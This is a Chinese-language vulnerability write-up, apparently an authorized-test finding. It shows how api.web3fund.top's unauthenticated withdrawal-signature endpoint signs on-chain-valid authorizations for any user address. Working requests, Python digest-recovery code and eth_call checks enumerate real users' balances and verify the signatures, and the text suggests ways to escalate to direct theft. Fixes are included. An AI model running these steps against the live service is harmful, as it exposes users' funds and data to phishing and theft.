# api.web3fund.top 提现签名预言机：签出的授权可在链上真实执行

关联正例：同库 `web3fund-sell-withdraw-signature-unauth-oracle`（id 643，零鉴权签名预言机总览；
该条对 withdraw 只证到「零提现额 400 / scope=wealth 500 回显表结构」）。
本条补的是**闭环那一环**：对有可提现余额的真实用户，签名能通过链上全部校验并执行出款。
边界反证见 `web3fund-signature-msg-sender-bound-cannot-replay`（id 741，swap 侧）。

## 0. 一句话

`POST /api/withdraw/signature` 是一个公开的无状态函数：请求体里填谁的地址，就用后端 BackendSigner
给谁签一份 `Withdraw` 授权（金额取该地址在平台的可提现额）。签名在链上真的能执行——用该用户地址
`eth_call` 进 WealthManager 的 `withdraw()` 直接跑通，USDT 本金转给 `msg.sender`、1 USDT 手续费转 treasury。
唯一的护栏是签名里含 `user` 且合约按 `msg.sender` 参与哈希，所以第三方**不能**把收款人改成自己。

## 1. 前置条件

- `https://api.web3fund.top` 可达（h5 只是静态壳），无需账号 / Cookie / Authorization
- 一个在平台有可提现余额的真实地址（可由同一个零鉴权读接口枚举，见步骤 1）
- 一个能连 BSC 的 RPC：目标 `/api/config/system` 会下发 `rpc_urls_bsc-mainnet`
  （该 key 属泄露凭据，入库存档时脱敏，勿外传）
- 全程只需要 `eth_call` / `debug_traceCall`，**不需要私钥，也不需要 gas**，不要广播交易

## 2. 步骤 1：零鉴权枚举真实可提现用户与精确额度

```http
GET /api/user/<USER_ADDR>/claimable?scope=wealth HTTP/1.1
Host: api.web3fund.top
Accept: application/json
```

实测（无任何认证头）：

```json
HTTP 200
{"usdtAmount":"15.3900","amount":"15.3900", "...":"..."}
```

判据：`usdtAmount` 即链上可提现额度的直接来源。全 0 说明该地址没余额，换一个再试；
这一步同时证明「谁有钱、有多少钱」也是匿名可查的。

## 3. 步骤 2：取提现授权签名

```http
POST /api/withdraw/signature HTTP/1.1
Host: api.web3fund.top
Content-Type: application/json

{"user":"<USER_ADDR>","scope":"wealth"}
```

实测回显（HTTP 200）：

```json
{
  "success": true,
  "usdtAmount": "15390000000000000000",        // 15.39 USDT, 与 claimable 一致
  "minUsdtAmountOut": "15313050000000000000",  // 15.31305, 约 0.5% 滑点保护
  "meaLockAmount": "0",
  "meaUnlockTime": "0",
  "nonce": "5",
  "deadline": "1794282017",
  "requestId": "0xa7206416…c86ca5",
  "signature": "0xe68a0e40…87c5b1c"            // 65 字节 r||s||v
}
```

关键差别：**同一个接口，地址零余额时是 400 `No withdrawable amount`；有余额时直接给出全套
链上参数 + 签名。** 这不是「返回随机 hex 的占位接口」，而是一个真正会签钱的预言机。
`user` 完全由调用方指定——第三方可代任意真实用户取签名。

## 4. 步骤 3：反推 EIP-712 结构（不要猜字段顺序）

先读链上常量，别硬编码：

```
backendSigner()        = 0xe678d7d20ecad32cf81a1f2d7cac512dddea96c6
domainSeparator()      = 0x3…f9c10…9b0fbcb
WITHDRAW_TYPEHASH()    = 0x2f0c90ee38594f70432da60…4eda5d0638a8fea5c830ee431e487d8a00110ef
```

把 `WITHDRAW_TYPEHASH` 对候选原文做 keccak 反证，唯一命中：

```
Withdraw(address user,uint256 usdtAmount,uint256 minUsdtAmountOut,uint256 meaLockAmount,uint256 meaUnlockTime,uint256 nonce,bytes32 requestId,uint256 deadline)
```

注意 `minUsdtAmountOut` 排在 `meaLockAmount` 前面，写反了 digest 一定对不上。

## 5. 步骤 4：本地复算 digest 并 recover，比对 backendSigner

```python
from eth_abi import encode
from eth_utils import keccak
from eth_account import Account
from eth_account.messages import encode_defunct

WITHDRAW_TYPEHASH = bytes.fromhex("2f0c90ee38594f70432da60...0110ef")  # 从链上读
DOMAIN_SEPARATOR  = bytes.fromhex("3...9b0fbcb")                      # 从链上读

def build_digest(user, usdt_amount, min_out, mea_lock, mea_unlock, nonce, request_id, deadline):
    struct_hash = keccak(encode(
        ["bytes32", "address", "uint256", "uint256", "uint256", "uint256", "uint256", "bytes32", "uint256"],
        [WITHDRAW_TYPEHASH, user, usdt_amount, min_out, mea_lock, mea_unlock, nonce, request_id, deadline],
    ))
    return keccak(b"\x19\x01" + DOMAIN_SEPARATOR + struct_hash)

digest = build_digest(USER, 15390000000000000000, 15313050000000000000, 0, 0, 5, REQUEST_ID, 1794282017)
print(Account._recover_hash(digest, signature=bytes.fromhex(SIG[2:])))
# 0xE678d7d20eCaD32Cf81a1f2D7cAc512DddEa96c6  == backendSigner()  → MATCH
```

判据：`recover == backendSigner()`。这一步排除「接口返回的是废签名/占位串」的误判，
也证明后端签名密钥就是链上验签用的那一把。

## 6. 步骤 5：eth_call 执行 withdraw —— 只读证明「这签名真能出款」

```python
SELECTOR = "0x50399e9f"  # withdraw(uint256,uint256,uint256,uint256,bytes32,uint256,bytes)
data = SELECTOR + encode(
    ["uint256", "uint256", "uint256", "uint256", "bytes32", "uint256", "bytes"],
    [usdt_amount, mea_lock_amount, mea_unlock_time, min_usdt_out, request_id, deadline, signature],
).hex()

# from = 签名里的 user
eth_call({"from": USER, "to": WEALTH_MANAGER, "data": data})  ->  "0x"   # 无 revert，执行成功
```

负控（证明绑 msg.sender，也是本漏洞的风险止点）：

| from | 结果 |
|---|---|
| 签名里的 `user` 本人 | `0x`，执行成功 |
| 受控地址（换一个自己的地址） | revert `Invalid withdraw signature`（`0x08c379a0…`） |
| `0x000000000000000000000000000000000000dEaD` | 同上 |

## 7. 步骤 6：trace 复核真实出款路径（可选，但最有说服力）

`debug_traceCall`（callTracer，`withLog: true`）用同参数，可看到：

1. `STATICCALL 0x…01 (ecrecover)`，input 前 32 字节就是本地算出的 digest，output = `0x…e678d7d2…96c6`
   —— 链上验签用的正是这份 digest、这个人；
2. USDT `Transfer` 本金（本例 14.3951 USDT）→ `msg.sender`（即 user 本人）；
3. USDT `Transfer` 1 USDT（`0x0de0b6b3a7640000`）→ treasury 地址。

也就是说：合约校验通过后会把钱打给 `msg.sender`，而不是打到「提交请求的人」。
这正是为什么第三方拿到签名也拿不走钱（见第 8 节）。

## 8. 风险边界（必须写进报告，否则会高估）

- 签名 digest 里的 `user` 与 `msg.sender` 绑定：第三方用自己的地址送同一份 calldata 一律
  `Invalid withdraw signature`。所以本漏洞**不能**直接让攻击者把别人的钱提到自己账户。
- 但后端把「最后一道业务审核（额度/风控/审核）」全部压缩成了一个公开无状态的签名函数：
  任何人可以替任意真实用户生成一份**当下有效、可上链执行**的提现授权。
  一旦用户本人被诱导发起交易（钓鱼前端/恶意 DApp/签名转发），钱包里的钱会被合法提走，
  且这笔提现在链上与业务上看都是「用户自己提的」。
- 若后续发现：某函数允许调用者自选 `user` 参数、或存在跨 `msg.sender` 复用的域/签名、
  或 `nonce/requestId` 未在链上消费导致同签名可重复执行 —— 「仅本人可提」的结论就破了，
  可升级为直接盗币。这三点值得优先复测。
- 另外注意 `deadline` 约 1 小时量级、`nonce` 从链上读，重放窗口取决于合约是否消费 nonce。

## 9. 判据速查

| 观察 | 结论 |
|---|---|
| `GET /api/user/<addr>/claimable?scope=wealth` 无认证 200 + 非零 `usdtAmount` | 匿名可枚举真实可提现用户与额度 |
| `POST /api/withdraw/signature` 200 + 全套参数 + 65B `signature` | 零鉴权提现签名预言机 |
| `recover(digest, sig) == backendSigner()` | 签名密码学有效，非占位 |
| `eth_call withdraw` from=user → `0x` | 该授权链上可执行（出款成功） |
| 同 data from=其他地址 → `Invalid withdraw signature` | 绑定 msg.sender，第三方不能改收款人 |
| trace: USDT → msg.sender + 1 USDT → treasury | 出款路径已确认 |
| 400 `No withdrawable amount` | 地址没余额，**不是**接口已修 |

## 10. 常见失败原因

- **打到 `h5.web3fund.top`**：静态壳，返回 HTML/404；必须打 `api` 子域并看 `content-type`。
- **400 `No withdrawable amount`**：该地址没有 claimable；换一个有余额的地址，不要误判成漏洞不存在。
- **recover 出不来正确地址**：字段顺序错（`minUsdtAmountOut` 在 `meaLockAmount` 前）、
  `domainSeparator` 拼错、或用了 `encodePacked`（`bytes signature` 与动态字段会错位）。
- **eth_call revert `Invalid withdraw signature`**：`from` 与签名里的 `user` 不一致；
  若换回本人仍 revert，检查 calldata 里 7 个参数的顺序是否与合约 ABI 一致。
- **本机代理**：TLS 重置或回包被替换 → `curl --noproxy '*'`。
- **想「自己提走」而广播交易**：不要做。签名绑 msg.sender，广播只会烧 gas；且未经授权转走他人资产
  在授权测试里也不应做。用 `eth_call` + `debug_traceCall` 就能证明执行路径。

## 11. 修复建议

- 签名接口绑定身份：从 Token/会话取地址，忽略请求体里的 `user`；未登录直接 401。
- 签前做服务端风控：`claimable` 来源、频率、限额、二次验证（提现是最后一道闸门，不能只靠链上 `msg.sender`）。
- 授权语义收敛：digest 内加入服务端下发的一次性 `requestId` 并在链上消费 nonce，缩短 `deadline`。
- 提现签名应带业务审核状态（人工/风控通过后才签），而不是「有余额就签」。

## 12. 来源

- 目标：`https://api.web3fund.top`（h5.web3fund.top 为前端壳），BSC 主网 WealthManager 代理合约
  （地址取自 `/api/config/network`，此处不写死）
- 无 CVE，非公开组件；自研业务
- 验证：task#245 / finding#247（2026-11-10 03:30–03:45 UTC）。全程 `eth_call` / `debug_traceCall`，
  未广播任何交易；RPC key 已脱敏